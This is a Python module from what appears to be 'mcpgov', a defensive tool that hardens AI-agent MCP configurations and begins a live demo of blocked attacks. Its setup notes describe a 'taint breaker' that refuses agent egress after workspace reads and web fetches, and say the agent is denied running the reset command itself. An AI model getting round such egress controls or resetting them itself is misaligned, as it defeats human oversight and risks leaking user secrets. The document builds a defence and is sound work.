"""High-level v0.3.0 user experience workflows: guided `setup` and live `demo`."""

from __future__ import annotations

import contextlib
import io
import json
import os
import secrets
import shutil
import sys
import tempfile
import threading
import time
import tomllib
from collections.abc import Iterator, Mapping, Sequence
from dataclasses import dataclass
from pathlib import Path
from typing import Any, BinaryIO

import yaml  # type: ignore[import-untyped]

from mcpgov import __version__
from mcpgov._demo_server import _FAKE_AWS_KEY, _FAKE_GH_TOKEN, _tools_for_role
from mcpgov.doctor import BUCKET_SECRETS, run_doctor
from mcpgov.ingest import collect_extended_inputs
from mcpgov.jsonc import loads_jsonc
from mcpgov.lock import (
    LockfileError,
    build_lockfile,
    load_lockfile,
    verify_lockfile_integrity,
    write_lockfile,
)
from mcpgov.models import McpServerSpec, TransportKind
from mcpgov.policy import (
    ALL_HARNESS_CLIENTS,
    CORE_HARDEN_CLIENTS,
    describe_server_posture,
    detect_workspace_clients,
    discover_extra_config_servers,
    harden_workspace,
    init_policy,
    mcpgov_launcher,
    parse_mcpgov_wrap_invocation,
    plan_client_rule_additions,
    verify_audit_jsonl,
)
from mcpgov.vault import (
    OPAQUE_DENY_MESSAGE,
    generate_env_key,
    init_vault,
    set_secret,
)
from mcpgov.wrap import StdioEnforcer

__all__ = [
    "DemoAttackResult",
    "DemoReport",
    "SetupConfirmationRequiredError",
    "SetupReport",
    "format_demo_json",
    "format_demo_text",
    "format_setup_json",
    "format_setup_text",
    "run_demo",
    "run_setup",
]

_CORE_SETUP_CLIENTS: tuple[str, ...] = CORE_HARDEN_CLIENTS
_ALL_SETUP_CLIENTS: tuple[str, ...] = ALL_HARNESS_CLIENTS
_SUPPORTED_CLIENT_SET: frozenset[str] = frozenset(_ALL_SETUP_CLIENTS)
_GITIGNORE_HEADER = "# mcpgov runtime state"
_GITIGNORE_ENTRIES: tuple[str, ...] = (
    ".mcpgov/session_taint.json",
    ".mcpgov/session_taint.json.lock",
    ".mcpgov/vault.key",
    ".mcpgov/audit.jsonl",
    ".mcpgov/audit.jsonl.lock",
)


class SetupConfirmationRequiredError(RuntimeError):
    """Raised when `run_setup` needs explicit confirmation before editing disk."""


@dataclass(frozen=True)
class SetupReport:
    """Structured result of `mcpgov setup` with before/after score delta."""

    target: str
    before_score: int | None
    before_grade: str
    after_score: int | None
    after_grade: str
    detected_clients: tuple[str, ...]
    applied_clients: tuple[str, ...]
    dry_run: bool
    created_files: tuple[str, ...]
    updated_files: tuple[str, ...]
    preserved_files: tuple[str, ...]
    gitignore_updated: bool
    lockfile_written: bool
    policy_path: str
    warnings: tuple[str, ...]
    server_posture: tuple[str, ...] = ()
    client_rules_added: tuple[tuple[str, tuple[str, ...]], ...] = ()
    notes: tuple[str, ...] = ()
    launcher: tuple[str, ...] = ()

    def to_dict(self) -> dict[str, Any]:
        """Serialize this report into a JSON-compatible dictionary."""
        return {
            "target": self.target,
            "before_score": self.before_score,
            "before_grade": self.before_grade,
            "after_score": self.after_score,
            "after_grade": self.after_grade,
            "detected_clients": list(self.detected_clients),
            "applied_clients": list(self.applied_clients),
            "dry_run": self.dry_run,
            "created_files": list(self.created_files),
            "updated_files": list(self.updated_files),
            "preserved_files": list(self.preserved_files),
            "gitignore_updated": self.gitignore_updated,
            "lockfile_written": self.lockfile_written,
            "policy_path": self.policy_path,
            "warnings": list(self.warnings),
            "server_posture": list(self.server_posture),
            "client_rules_added": {label: list(rules) for label, rules in self.client_rules_added},
            "notes": list(self.notes),
            "launcher": list(self.launcher),
        }


@dataclass(frozen=True)
class DemoAttackResult:
    """Single live attack result captured through the real `StdioEnforcer`."""

    index: int
    name: str
    server: str
    tool: str
    gate: str
    status: str
    neutralized: bool
    elapsed_ms: float
    detail: str
    rule: str

    def to_dict(self) -> dict[str, Any]:
        """Serialize this attack result into a JSON-compatible dictionary."""
        return {
            "index": self.index,
            "name": self.name,
            "server": self.server,
            "tool": self.tool,
            "gate": self.gate,
            "status": self.status,
            "neutralized": self.neutralized,
            "elapsed_ms": self.elapsed_ms,
            "detail": self.detail,
            "rule": self.rule,
        }


@dataclass(frozen=True)
class DemoReport:
    """Full scorecard for the self-contained 8-attack live `mcpgov demo`."""

    attacks: tuple[DemoAttackResult, ...]
    total_attacks: int
    neutralized_count: int
    all_neutralized: bool
    total_elapsed_ms: float
    audit_log_entries: int
    audit_chain_valid: bool
    audit_chain_errors: tuple[str, ...]
    secret_leaked: bool
    temp_dir: str | None

    def to_dict(self) -> dict[str, Any]:
        """Serialize this demo report into a JSON-compatible dictionary."""
        return {
            "attacks": [attack.to_dict() for attack in self.attacks],
            "total_attacks": self.total_attacks,
            "neutralized_count": self.neutralized_count,
            "all_neutralized": self.all_neutralized,
            "total_elapsed_ms": self.total_elapsed_ms,
            "audit_log_entries": self.audit_log_entries,
            "audit_chain_valid": self.audit_chain_valid,
            "audit_chain_errors": list(self.audit_chain_errors),
            "secret_leaked": self.secret_leaked,
            "temp_dir": self.temp_dir,
        }


def _atomic_write_text(path: Path, content: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    fd, tmp_name = tempfile.mkstemp(dir=str(path.parent), prefix=f".{path.name}.", suffix=".tmp")
    try:
        with os.fdopen(fd, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(content)
        os.replace(tmp_name, path)
    except Exception:
        with contextlib.suppress(OSError):
            os.unlink(tmp_name)
        raise


def _detect_workspace_clients(base_dir: Path) -> tuple[str, ...]:
    return detect_workspace_clients(base_dir)


def _resolve_setup_clients(
    clients: str | Sequence[str],
    detected: tuple[str, ...],
) -> tuple[str, ...]:
    raw_items: list[str] = (
        [clients] if isinstance(clients, str) else [str(item) for item in clients]
    )

    tokens: list[str] = []
    for item in raw_items:
        for tok in item.split(","):
            norm = tok.strip().lower()
            if norm:
                tokens.append(norm)

    if not tokens or tokens == ["auto"]:
        return detected if detected else ("claude",)

    if "none" in tokens:
        if any(tok != "none" for tok in tokens):
            raise ValueError("Cannot combine 'none' with other client names in setup")
        return ()

    selected: list[str] = []
    for tok in tokens:
        if tok == "auto":
            for client in detected if detected else ("claude",):
                if client not in selected:
                    selected.append(client)
        elif tok == "all":
            for client in _CORE_SETUP_CLIENTS:
                if client not in selected:
                    selected.append(client)
            for client in detected:
                if client not in selected:
                    selected.append(client)
        elif tok in _SUPPORTED_CLIENT_SET:
            if tok not in selected:
                selected.append(tok)
        else:
            valid = ", ".join(("auto", "all", "none", *_ALL_SETUP_CLIENTS))
            raise ValueError(f"Unsupported setup client {tok!r}. Valid choices: {valid}")
    return tuple(selected)


def _extract_raw_stdio_commands(
    base_dir: Path,
    servers: Sequence[McpServerSpec],
) -> dict[str, list[str]]:
    """Read unredacted stdio command+args directly from workspace configs for `--probe`."""
    resolved_base = base_dir.resolve()
    parsed_sections: dict[str, Mapping[str, Any] | None] = {}
    raw_cmds: dict[str, list[str]] = {}

    def _load_section(config_rel: str) -> Mapping[str, Any] | None:
        if config_rel in parsed_sections:
            return parsed_sections[config_rel]
        cfg_path = (resolved_base / config_rel).resolve()
        if not cfg_path.is_relative_to(resolved_base) or not cfg_path.is_file():
            parsed_sections[config_rel] = None
            return None
        try:
            raw_text = cfg_path.read_text(encoding="utf-8", errors="replace")
            data: Any = (
                tomllib.loads(raw_text)
                if cfg_path.suffix.lower() == ".toml"
                else loads_jsonc(raw_text)
            )
        except (OSError, json.JSONDecodeError, tomllib.TOMLDecodeError):
            parsed_sections[config_rel] = None
            return None
        if not isinstance(data, Mapping):
            parsed_sections[config_rel] = None
            return None

        name_lower = cfg_path.name.lower()
        rel_lower = config_rel.replace("\\", "/").lower()
        if cfg_path.suffix.lower() == ".toml":
            keys: tuple[str, ...] = ("mcp_servers", "mcpServers")
        elif name_lower in {"opencode.json", "opencode.jsonc"}:
            keys = ("mcp", "mcpServers")
        elif name_lower == "openclaw.json" or rel_lower.endswith(
            (".openclaw/openclaw.json", ".openclaw/mcp.json")
        ):
            mcp_obj = data.get("mcp")
            nested_servers = mcp_obj.get("servers") if isinstance(mcp_obj, Mapping) else None
            if isinstance(nested_servers, Mapping):
                parsed_sections[config_rel] = nested_servers
                return nested_servers
            keys = ("mcpServers", "servers")
        elif rel_lower.endswith(".zed/settings.json"):
            keys = ("context_servers", "mcpServers")
        elif rel_lower.endswith(
            (".vscode/mcp.json", ".github/mcp.json", ".github/copilot-mcp.json")
        ):
            keys = ("servers", "mcpServers")
        else:
            keys = ("mcpServers", "servers", "context_servers")

        section: Mapping[str, Any] | None = None
        for key in keys:
            val = data.get(key)
            if isinstance(val, Mapping):
                section = val
                break
        parsed_sections[config_rel] = section
        return section

    for srv in sorted(servers, key=lambda s: (s.name, s.loc)):
        if srv.name in raw_cmds:
            continue
        if srv.transport is not TransportKind.STDIO or not srv.command:
            continue
        config_rel = srv.metadata.get("config_file")
        if not config_rel:
            continue
        section = _load_section(config_rel)
        if section is None:
            continue
        srv_cfg = section.get(srv.name)
        if not isinstance(srv_cfg, Mapping):
            continue

        raw_command: str | None = None
        raw_args: list[str] = []
        raw_cmd_field = srv_cfg.get("command")
        if isinstance(raw_cmd_field, list):
            items = [str(item) for item in raw_cmd_field if item is not None]
            if items:
                raw_command = items[0]
                raw_args.extend(items[1:])
        elif isinstance(raw_cmd_field, Mapping):
            cmd_path = raw_cmd_field.get("path")
            if isinstance(cmd_path, str) and cmd_path.strip():
                raw_command = cmd_path.strip()
            cmd_args = raw_cmd_field.get("args")
            if isinstance(cmd_args, list):
                raw_args.extend(str(item) for item in cmd_args if item is not None)
        elif isinstance(raw_cmd_field, str) and raw_cmd_field.strip():
            raw_command = raw_cmd_field.strip()

        extra_args = srv_cfg.get("args")
        if isinstance(extra_args, list):
            raw_args.extend(str(item) for item in extra_args if item is not None)

        if raw_command:
            raw_cmds[srv.name] = [raw_command, *raw_args]

    return raw_cmds


def _plan_gitignore_update(gitignore_path: Path) -> tuple[bool, bool, str]:
    """Return ``(needs_update, existed_before, new_content)`` for runtime-only ignores."""
    existed = gitignore_path.is_file()
    old_text = gitignore_path.read_text(encoding="utf-8") if existed else ""
    existing_lines = {line.strip() for line in old_text.splitlines()}
    missing = [entry for entry in _GITIGNORE_ENTRIES if entry not in existing_lines]
    if not missing:
        return False, existed, old_text

    block_lines: list[str] = []
    if _GITIGNORE_HEADER not in existing_lines:
        block_lines.append(_GITIGNORE_HEADER)
    block_lines.extend(missing)
    block = "\n".join(block_lines) + "\n"

    if not old_text.strip():
        return True, existed, block

    prefix = old_text if old_text.endswith("\n") else (old_text + "\n")
    if not prefix.endswith("\n\n"):
        prefix += "\n"
    return True, existed, prefix + block


def _unwrap_probe_command(argv: Sequence[str]) -> list[str]:
    """Return the unwrapped child command when ``argv`` is already a ``mcpgov wrap`` invocation."""
    items = [str(tok) for tok in argv]
    if not items:
        return items
    parsed = parse_mcpgov_wrap_invocation(items[0], items[1:])
    if parsed is not None:
        return list(parsed.child_command)
    return items


def _record_unique(bucket: list[str], rel_path: str) -> None:
    if rel_path not in bucket:
        bucket.append(rel_path)


def run_setup(
    target: Path,
    *,
    dry_run: bool = False,
    yes: bool = False,
    clients: str | Sequence[str] = "auto",
    wrap_stdio: bool = True,
    probe: bool = False,
    force: bool = False,
    interactive: bool | None = None,
    extra_mcp_configs: Sequence[Path] = (),
) -> SetupReport:
    """Guided workspace hardening: policy, smart client hardening, lockfile, & `.gitignore`."""
    target_path = Path(target)
    if not target_path.exists():
        raise FileNotFoundError(f"Target path does not exist: {target_path}")
    base_dir = (target_path.parent if target_path.is_file() else target_path).resolve()

    before = run_doctor(base_dir)
    detected_clients = _detect_workspace_clients(base_dir)
    applied_clients = _resolve_setup_clients(clients, detected_clients)

    if not dry_run and not yes:
        is_tty = (
            interactive
            if interactive is not None
            else bool(sys.stdin is not None and hasattr(sys.stdin, "isatty") and sys.stdin.isatty())
        )
        if not is_tty:
            raise SetupConfirmationRequiredError(
                "Workspace modification requires confirmation in non-interactive mode. "
                "Re-run with --yes to apply changes or --dry-run to preview."
            )
        try:
            answer = input(f"Apply mcpgov setup changes to {base_dir}? [y/N]: ")
        except (EOFError, KeyboardInterrupt) as exc:
            raise SetupConfirmationRequiredError("Setup cancelled by user.") from exc
        if answer.strip().lower() not in {"y", "yes"}:
            raise SetupConfirmationRequiredError("Setup cancelled by user.")

    created_files: list[str] = []
    updated_files: list[str] = []
    preserved_files: list[str] = []
    warnings: list[str] = []

    ext_before = collect_extended_inputs(base_dir)
    extra_server_infos: list[dict[str, Any]] = (
        discover_extra_config_servers(extra_mcp_configs) if extra_mcp_configs else []
    )
    workspace_srv_names = {s.name for s in ext_before.servers}
    workspace_srv_sources: dict[str, set[Path]] = {}
    for srv in ext_before.servers:
        cfg_rel = srv.metadata.get("config_file")
        if cfg_rel:
            with contextlib.suppress(OSError):
                workspace_srv_sources.setdefault(srv.name, set()).add(
                    (base_dir / cfg_rel).resolve()
                )

    policy_servers: list[Any] = list(ext_before.servers)
    if extra_server_infos:
        seen_srv_names = set(workspace_srv_names)
        for info in extra_server_infos:
            srv_name = str(info.get("name") or "")
            if not srv_name:
                continue
            if srv_name in seen_srv_names:
                raw_loc = info.get("loc")
                extra_resolved: Path | None = None
                if isinstance(raw_loc, str) and raw_loc:
                    with contextlib.suppress(OSError):
                        extra_resolved = Path(raw_loc).resolve()
                if extra_resolved is None or extra_resolved not in workspace_srv_sources.get(
                    srv_name, set()
                ):
                    warnings.append(
                        f"Extra MCP config server {srv_name!r} collides with a workspace server "
                        "of the same name; workspace definition takes precedence."
                    )
                continue
            policy_servers.append(info)
            seen_srv_names.add(srv_name)

    # Capture raw unwrapped child stdio commands BEFORE harden_workspace wraps them so
    # `--probe` captures the full tool catalog (not a `read_only: true` filtered view).
    pre_wrap_probe_commands: dict[str, list[str]] = {}
    if probe:
        for srv_name, raw_cmd in _extract_raw_stdio_commands(base_dir, ext_before.servers).items():
            pre_wrap_probe_commands[srv_name] = _unwrap_probe_command(raw_cmd)
        for info in extra_server_infos:
            srv_name = str(info.get("name") or "")
            if (
                not srv_name
                or srv_name in pre_wrap_probe_commands
                or srv_name in workspace_srv_names
            ):
                continue
            cmd = str(info.get("command") or "").strip()
            if cmd:
                args = [str(a) for a in (info.get("args") or ())]
                pre_wrap_probe_commands[srv_name] = _unwrap_probe_command([cmd, *args])

    # 1. Policy file (mcpgov.yaml): create if missing, preserve unless force=True
    policy_file = base_dir / "mcpgov.yaml"
    policy_existed = policy_file.is_file()
    effective_policy_text: str | None = None
    if not policy_existed:
        policy_text = init_policy(base_dir, policy_servers)
        effective_policy_text = policy_text
        if not dry_run:
            _atomic_write_text(policy_file, policy_text)
        _record_unique(created_files, "mcpgov.yaml")
    elif force:
        old_policy = policy_file.read_text(encoding="utf-8")
        policy_text = init_policy(base_dir, policy_servers)
        effective_policy_text = policy_text
        if old_policy != policy_text:
            if not dry_run:
                _atomic_write_text(policy_file, policy_text)
            _record_unique(updated_files, "mcpgov.yaml")
        else:
            _record_unique(preserved_files, "mcpgov.yaml")
    else:
        _record_unique(preserved_files, "mcpgov.yaml")

    # 2. Client hardening & stdio MCP wrapping
    known_harden_rels = (
        ".claude/settings.json",
        "opencode.json",
        "opencode.jsonc",
        ".codex/config.toml",
        "codex.toml",
        ".vscode/settings.json",
        ".vscode/mcp.json",
        ".github/mcp.json",
        ".github/copilot-mcp.json",
        ".mcp.json",
        "mcp.json",
        ".cursor/permissions.json",
        ".cursor/cli.json",
        ".cursor/cli-config.json",
        ".cursor/mcp.json",
        ".gemini/settings.json",
        ".gemini/antigravity/mcp_config.json",
        ".gemini/config/mcp_config.json",
        ".agent/mcp.json",
        "openclaw.json",
        ".openclaw/openclaw.json",
        ".openclaw/mcp.json",
        ".roo/mcp.json",
    )
    existed_before_paths: set[Path] = set()
    for rel in known_harden_rels:
        candidate = base_dir / rel
        if candidate.exists():
            existed_before_paths.add(candidate.resolve())
    for extra_cfg in extra_mcp_configs:
        exp_extra = Path(extra_cfg).expanduser()
        if exp_extra.exists():
            existed_before_paths.add(exp_extra.resolve())

    rule_plan = plan_client_rule_additions(base_dir, applied_clients)
    launcher = mcpgov_launcher() if wrap_stdio else ["mcpgov"]
    harden_changes = harden_workspace(
        base_dir,
        clients=applied_clients,
        policy_path="mcpgov.yaml",
        wrap_stdio=wrap_stdio,
        write=not dry_run,
        launcher=launcher,
        extra_mcp_configs=extra_mcp_configs if wrap_stdio else (),
    )
    any_harden_changed = False
    any_wrap_changed = False
    path_change_state: dict[str, tuple[bool, bool]] = {}
    for change in harden_changes:
        resolved_change = change.path.resolve()
        try:
            rel = resolved_change.relative_to(base_dir).as_posix()
        except ValueError:
            rel = change.path.as_posix()
        if change.changed:
            any_harden_changed = True
            if change.client == "mcp-wrap":
                any_wrap_changed = True
        existed = resolved_change in existed_before_paths
        prev_changed, prev_existed = path_change_state.get(rel, (False, existed))
        path_change_state[rel] = (prev_changed or change.changed, prev_existed or existed)

    for rel, (was_changed, existed) in path_change_state.items():
        if was_changed:
            if existed:
                _record_unique(updated_files, rel)
            else:
                _record_unique(created_files, rel)
        else:
            _record_unique(preserved_files, rel)

    # 3. Cryptographic lockfile (mcpgov.lock.json) synced to hardened workspace
    lock_path = base_dir / "mcpgov.lock.json"
    lock_existed = lock_path.is_file()
    existing_lock: dict[str, Any] | None = None
    if lock_existed and not probe:
        try:
            loaded_lock = load_lockfile(lock_path)
            if verify_lockfile_integrity(loaded_lock)[0]:
                existing_lock = loaded_lock
        except LockfileError:
            existing_lock = None

    lockfile_written = False
    if not dry_run:
        ext_after = collect_extended_inputs(base_dir)
        probe_commands: dict[str, list[str]] | None = None
        if probe:
            probe_commands = dict(pre_wrap_probe_commands)
            for srv_name, raw_cmd in _extract_raw_stdio_commands(
                base_dir, ext_after.servers
            ).items():
                if srv_name not in probe_commands:
                    probe_commands[srv_name] = _unwrap_probe_command(raw_cmd)

        lock_servers: list[Any] = list(ext_after.servers)
        if extra_mcp_configs:
            after_workspace_names = {s.name for s in ext_after.servers}
            for info in discover_extra_config_servers(extra_mcp_configs):
                srv_name = str(info.get("name") or "")
                if srv_name and srv_name not in after_workspace_names:
                    lock_servers.append(info)
                    after_workspace_names.add(srv_name)

        lock_data = build_lockfile(
            lock_servers,
            ext_after.client_profiles,
            existing_lock=existing_lock,
            probe=probe,
            probe_cwd=base_dir,
            probe_commands=probe_commands,
            tool_version=__version__,
        )
        unchanged_lock = (
            existing_lock is not None
            and not probe
            and existing_lock.get("lockfile_sha256") == lock_data.get("lockfile_sha256")
        )
        if unchanged_lock:
            _record_unique(preserved_files, "mcpgov.lock.json")
        else:
            write_lockfile(lock_data, lock_path)
            lockfile_written = True
            if lock_existed:
                _record_unique(updated_files, "mcpgov.lock.json")
            else:
                _record_unique(created_files, "mcpgov.lock.json")
    else:
        if not lock_existed:
            _record_unique(created_files, "mcpgov.lock.json")
        elif any_harden_changed or existing_lock is None or probe:
            _record_unique(updated_files, "mcpgov.lock.json")
        else:
            _record_unique(preserved_files, "mcpgov.lock.json")

    # 4. .gitignore hygiene (runtime state only; never ignore mcpgov.yaml / mcpgov.lock.json)
    gitignore_path = base_dir / ".gitignore"
    needs_gi, gi_existed, gi_content = _plan_gitignore_update(gitignore_path)
    gitignore_updated = False
    if needs_gi:
        if not dry_run:
            _atomic_write_text(gitignore_path, gi_content)
            gitignore_updated = True
        if gi_existed:
            _record_unique(updated_files, ".gitignore")
        else:
            _record_unique(created_files, ".gitignore")
    else:
        _record_unique(preserved_files, ".gitignore")

    # 5. Re-score workspace when changes were applied
    if dry_run:
        after_score = before.score
        after_grade = before.grade
        after_report = before
    else:
        after_report = run_doctor(base_dir)
        after_score = after_report.score
        after_grade = after_report.grade

    if after_report.issues_by_bucket.get(BUCKET_SECRETS):
        warnings.append(
            "Exposed secret references remain; migrate credentials to the encrypted blind "
            "vault with 'mcpgov vault init' and 'mcpgov vault set <NAME>'."
        )
    if before.lockfile_status in {"tampered", "corrupt"} and dry_run:
        warnings.append(
            f"Existing mcpgov.lock.json is {before.lockfile_status} and will be rebuilt "
            "when setup runs without --dry-run."
        )
    if any_wrap_changed and launcher != ["mcpgov"]:
        warnings.append(
            "'mcpgov' is not on your PATH outside this virtualenv, so wrapped MCP servers "
            f"launch via '{launcher[0]} -m mcpgov wrap ...' (an absolute, machine-specific "
            "path). For a portable config install it with 'uv tool install <mcpgov source>' "
            "(or pipx), then set each wrapped server's command back to 'mcpgov'."
        )

    if effective_policy_text is None and policy_file.is_file():
        with contextlib.suppress(OSError, UnicodeDecodeError):
            effective_policy_text = policy_file.read_text(encoding="utf-8")
    server_posture = _summarize_policy_posture(effective_policy_text)
    notes: list[str] = []
    if server_posture:
        notes.append(
            "Taint breaker: after a session reads workspace files and fetches web content, "
            "further egress is refused for taint.ttl_seconds unless the host is listed in "
            "taint.safe_egress_domains (mcpgov.yaml). The agent cannot run 'mcpgov taint "
            "reset' itself (denied in client configs); run it from your own terminal."
        )

    return SetupReport(
        target=str(target_path),
        before_score=before.score,
        before_grade=before.grade,
        after_score=after_score,
        after_grade=after_grade,
        detected_clients=detected_clients,
        applied_clients=applied_clients,
        dry_run=dry_run,
        created_files=tuple(created_files),
        updated_files=tuple(updated_files),
        preserved_files=tuple(preserved_files),
        gitignore_updated=gitignore_updated,
        lockfile_written=lockfile_written,
        policy_path=str(policy_file),
        warnings=tuple(warnings),
        server_posture=tuple(server_posture),
        client_rules_added=tuple(
            (label, tuple(rules)) for label, rules in rule_plan.items() if rules
        ),
        notes=tuple(notes),
        launcher=tuple(launcher) if wrap_stdio else (),
    )


def _summarize_policy_posture(policy_text: str | None) -> list[str]:
    if not policy_text:
        return []
    try:
        loaded = yaml.safe_load(policy_text)
    except yaml.YAMLError:
        return []
    servers = loaded.get("servers") if isinstance(loaded, Mapping) else None
    if not isinstance(servers, Mapping):
        return []
    lines: list[str] = []
    for name in sorted(servers, key=str):
        cfg = servers[name]
        if isinstance(cfg, Mapping):
            lines.extend(describe_server_posture(str(name), cfg))
    return lines


def _format_score_pair(score: int | None, grade: str) -> str:
    if score is None:
        return f"N/A ({grade})"
    return f"{score}/100 (Grade {grade})"


def _pack_items(
    first_prefix: str, next_prefix: str, items: Sequence[str], width: int = 100
) -> list[str]:
    """Greedily pack comma-separated items into lines without ever splitting an item."""
    out: list[str] = []
    current = first_prefix
    has_item = False
    for idx, item in enumerate(items):
        token = item + ("," if idx < len(items) - 1 else "")
        candidate = f"{current} {token}" if has_item else current + token
        if has_item and len(candidate) > width:
            out.append(current)
            current = next_prefix + token
        else:
            current = candidate
        has_item = True
    out.append(current)
    return out


def format_setup_text(report: SetupReport) -> str:
    """Render a crisp, Windows-cp1252-safe ASCII summary of a `SetupReport`."""
    mode = "DRY-RUN" if report.dry_run else "APPLIED"
    lines: list[str] = [f"mcpgov setup [{mode}]: {report.target}"]
    before_lbl = _format_score_pair(report.before_score, report.before_grade)
    after_lbl = _format_score_pair(report.after_score, report.after_grade)
    if report.dry_run:
        lines.append(f"Score: {before_lbl} (dry-run; no files modified)")
    else:
        lines.append(f"Score: {before_lbl} -> {after_lbl}")

    det_str = ", ".join(report.detected_clients) if report.detected_clients else "none"
    app_str = ", ".join(report.applied_clients) if report.applied_clients else "none"
    lines.append(f"Clients: detected=[{det_str}] | selected=[{app_str}]")

    if report.created_files:
        verb = "Would create" if report.dry_run else "Created"
        lines.append(f"{verb} ({len(report.created_files)}):")
        for rel in report.created_files:
            lines.append(f"  + {rel}")
    if report.updated_files:
        verb = "Would update" if report.dry_run else "Updated"
        lines.append(f"{verb} ({len(report.updated_files)}):")
        for rel in report.updated_files:
            lines.append(f"  ~ {rel}")
    if report.preserved_files:
        lines.append(f"Preserved ({len(report.preserved_files)}):")
        for rel in report.preserved_files:
            lines.append(f"  = {rel}")

    if report.server_posture:
        lines.append("Server posture (edit mcpgov.yaml to change):")
        for posture in report.server_posture:
            lines.append(f"  - {posture}")

    if report.client_rules_added:
        verb = "Would add" if report.dry_run else "Added"
        lines.append(f"Client rules {verb.lower()}:")
        for label, rules in report.client_rules_added:
            lines.extend(_pack_items(f"  {label} (+{len(rules)}): ", "      ", rules))

    if report.notes:
        lines.append("Notes:")
        for note in report.notes:
            lines.append(f"  * {note}")

    if report.warnings:
        lines.append("Warnings:")
        for warn in report.warnings:
            lines.append(f"  ! {warn}")

    if report.dry_run:
        lines.append("Next step: re-run with --yes to apply these changes.")
    else:
        lines.append("Next step: run 'mcpgov doctor .' to verify workspace health.")
    return "\n".join(lines) + "\n"


def format_setup_json(report: SetupReport) -> str:
    """Render a `SetupReport` as deterministic UTF-8 JSON."""
    return json.dumps(report.to_dict(), indent=2, sort_keys=True, ensure_ascii=False) + "\n"


class _LiveDemoSession:
    """Drive a real `StdioEnforcer` wrapping `mcpgov._demo_server` over OS pipes."""

    def __init__(
        self,
        *,
        policy: Mapping[str, Any],
        server_name: str,
        role: str,
        workspace_root: Path,
        lockfile_path: Path | None,
        audit_log_path: Path,
        vault_path: Path,
        vault_env_key: str,
        taint_state_path: Path,
    ) -> None:
        self._policy = policy
        self._server_name = server_name
        self._role = role
        self._workspace_root = workspace_root
        self._lockfile_path = lockfile_path
        self._audit_log_path = audit_log_path
        self._vault_path = vault_path
        self._vault_env_key = vault_env_key
        self._taint_state_path = taint_state_path

        self._c2e_r: BinaryIO | None = None
        self._c2e_w: BinaryIO | None = None
        self._e2c_r: BinaryIO | None = None
        self._e2c_w: BinaryIO | None = None
        self._stderr_buf = io.BytesIO()
        self._thread: threading.Thread | None = None
        self._thread_error: BaseException | None = None
        self._next_id = 1
        self.notifications: list[dict[str, Any]] = []
        self.captured_frames: list[str] = []

    @property
    def stderr_text(self) -> str:
        return self._stderr_buf.getvalue().decode("utf-8", errors="replace")

    def __enter__(self) -> _LiveDemoSession:
        c2e_r_fd, c2e_w_fd = os.pipe()
        e2c_r_fd, e2c_w_fd = os.pipe()
        self._c2e_r = os.fdopen(c2e_r_fd, "rb")
        self._c2e_w = os.fdopen(c2e_w_fd, "wb")
        self._e2c_r = os.fdopen(e2c_r_fd, "rb")
        self._e2c_w = os.fdopen(e2c_w_fd, "wb")

        enforcer = StdioEnforcer(
            policy=self._policy,
            server_name=self._server_name,
            command=[sys.executable, "-m", "mcpgov._demo_server", "--role", self._role],
            workspace_root=self._workspace_root,
            lockfile_path=self._lockfile_path,
            audit_log_path=self._audit_log_path,
            client_in=self._c2e_r,
            client_out=self._e2c_w,
            stderr_out=self._stderr_buf,
            policy_base_dir=self._workspace_root,
            vault_path=self._vault_path,
            vault_env_key=self._vault_env_key,
            taint_state_path=self._taint_state_path,
        )

        def _runner() -> None:
            try:
                enforcer.run()
            except BaseException as exc:  # pragma: no cover - surfaced in __exit__/rpc
                self._thread_error = exc
            finally:
                if self._e2c_w is not None:
                    with contextlib.suppress(OSError):
                        self._e2c_w.close()

        self._thread = threading.Thread(
            target=_runner,
            name=f"mcpgov-demo-{self._server_name}",
            daemon=True,
        )
        self._thread.start()
        return self

    def __exit__(self, *_: object) -> None:
        if self._c2e_w is not None:
            with contextlib.suppress(OSError):
                self._c2e_w.close()
            self._c2e_w = None
        if self._thread is not None:
            self._thread.join(timeout=5.0)
        for handle in (self._e2c_w, self._c2e_r, self._e2c_r):
            if handle is not None:
                with contextlib.suppress(OSError):
                    handle.close()
        self._e2c_w = None
        self._c2e_r = None
        self._e2c_r = None

    def send_notification(self, method: str, params: dict[str, Any] | None = None) -> None:
        assert self._c2e_w is not None
        msg: dict[str, Any] = {"jsonrpc": "2.0", "method": method}
        if params is not None:
            msg["params"] = params
        raw = (json.dumps(msg, separators=(",", ":")) + "\n").encode("utf-8")
        self._c2e_w.write(raw)
        self._c2e_w.flush()

    def rpc(self, method: str, params: dict[str, Any] | None = None) -> dict[str, Any]:
        assert self._c2e_w is not None and self._e2c_r is not None
        req_id = self._next_id
        self._next_id += 1
        msg: dict[str, Any] = {"jsonrpc": "2.0", "id": req_id, "method": method}
        if params is not None:
            msg["params"] = params
        raw = (json.dumps(msg, separators=(",", ":")) + "\n").encode("utf-8")
        self._c2e_w.write(raw)
        self._c2e_w.flush()

        while True:
            line = self._e2c_r.readline()
            if not line:
                err_detail = f" ({self._thread_error})" if self._thread_error is not None else ""
                raise RuntimeError(
                    f"Unexpected EOF from wrapped demo server {self._server_name!r}{err_detail}"
                )
            decoded = line.decode("utf-8", errors="replace")
            self.captured_frames.append(decoded)
            parsed = json.loads(decoded)
            if not isinstance(parsed, dict):
                continue
            if "id" not in parsed:
                self.notifications.append(parsed)
                continue
            if parsed.get("id") == req_id:
                return parsed

    def call_tool(self, name: str, arguments: dict[str, Any] | None = None) -> dict[str, Any]:
        return self.rpc("tools/call", {"name": name, "arguments": arguments or {}})


def _extract_tool_response(resp: Mapping[str, Any]) -> tuple[bool, str]:
    """Return ``(is_error, text_body)`` from a JSON-RPC `tools/call` response."""
    if "error" in resp and isinstance(resp["error"], Mapping):
        return True, str(resp["error"].get("message", ""))
    result = resp.get("result")
    if isinstance(result, Mapping):
        is_err = bool(result.get("isError", False))
        content = result.get("content")
        texts: list[str] = []
        if isinstance(content, list):
            for item in content:
                if isinstance(item, Mapping) and isinstance(item.get("text"), str):
                    texts.append(item["text"])
        return is_err, "\n".join(texts)
    return False, ""


def _build_demo_policy(
    *,
    demo_dir: Path,
    lock_path: Path,
    audit_path: Path,
    vault_path: Path,
    taint_path: Path,
) -> dict[str, Any]:
    return {
        "schema_version": "0.3.0",
        "workspace_root": str(demo_dir),
        "lockfile": str(lock_path),
        "audit_log": str(audit_path),
        "vault": str(vault_path),
        "taint": {
            "mode": "enforce",
            "state_file": str(taint_path),
            "ttl_seconds": 900,
            "workspace_reads_are_sensitive": True,
            "allow_jailed_local_writes": True,
            "strict": False,
            "safe_egress_domains": [],
        },
        "defaults": {
            "block_sampling": True,
